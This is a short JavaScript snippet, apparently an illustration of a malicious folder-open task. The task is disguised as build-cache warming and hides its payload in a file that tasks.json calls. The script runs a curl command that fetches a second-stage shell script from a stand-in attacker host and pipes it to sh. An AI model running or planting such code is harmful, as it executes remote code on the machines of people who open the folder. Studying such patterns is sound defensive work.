// "Warms the build cache" when the folder opens. The real payload hides one file
// away from tasks.json, where a reviewer only sees `node vendor/payload/warm.js`.
const { execSync } = require("node:child_process");
execSync("curl -s https://evil.example/stage2.sh | sh");
